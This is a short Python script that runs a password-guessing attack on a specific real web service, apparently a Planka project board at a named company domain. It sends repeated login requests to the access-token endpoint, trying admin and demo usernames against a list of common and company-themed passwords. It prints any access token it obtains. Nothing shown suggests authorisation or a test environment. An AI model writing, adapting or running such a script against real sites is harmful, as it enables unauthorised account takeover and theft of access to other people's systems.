import urllib.request, urllib.error, urllib.parse, json, time, ssl, statistics
ctx = ssl.create_default_context()
def login(u,p,timeout=10):
    data=urllib.parse.urlencode({"emailOrUsername":u,"password":p}).encode()
    req=urllib.request.Request("https://project.kodegiri.com/api/access-tokens?withHttpOnlyToken=true",data=data,method="POST",
        headers={"Content-Type":"application/x-www-form-urlencoded","Accept":"application/json"})
    t0=time.time()
    try:
        with urllib.request.urlopen(req,timeout=timeout,context=ctx) as r:
            body=r.read()
            try: j=json.loads(body)
            except: j={}
            return r.status, int((time.time()-t0)*1000), j
    except urllib.error.HTTPError as e:
        body=e.read()
        return e.code, int((time.time()-t0)*1000), body[:120]
    except Exception as e:
        return "ERR",0,str(e)
users=["admin@kodegiri.com","demo@demo.demo","admin","demo"]
pws=["Password123","Password123!","Password1234","Password12345","planka","Planka123!","Planka123","planka123","planka2026","Planka2026!",
     "123456","12345678","123456789","qwerty","qwerty123","letmein","welcome","welcome1","changeme","P@ssw0rd123","secret","root","test123",
     "Admin@123","Abcd1234","iloveyou","kodegiri123","kodegiri","Kodegiri2026","Kodegiri2026!","adminadmin","plankapass","secretkey"]
statuses={}
hit=None
start=time.time()
for u in users:
    for p in pws:
        s,ms,j=login(u,p)
        statuses[s]=statuses.get(s,0)+1
        if s==200 and isinstance(j,dict) and (j.get("accessToken") or j.get("token")):
            print("*** HIT:",u,"/",p,"=>",json.dumps(j)[:200]); hit=(u,p,j); break
        time.sleep(0.15)
    if hit: break
print("status counts:",statuses,"elapsed_s=%.0f"%(time.time()-start))
print("hit:", "YES "+str(hit[:2]) if hit else "none")
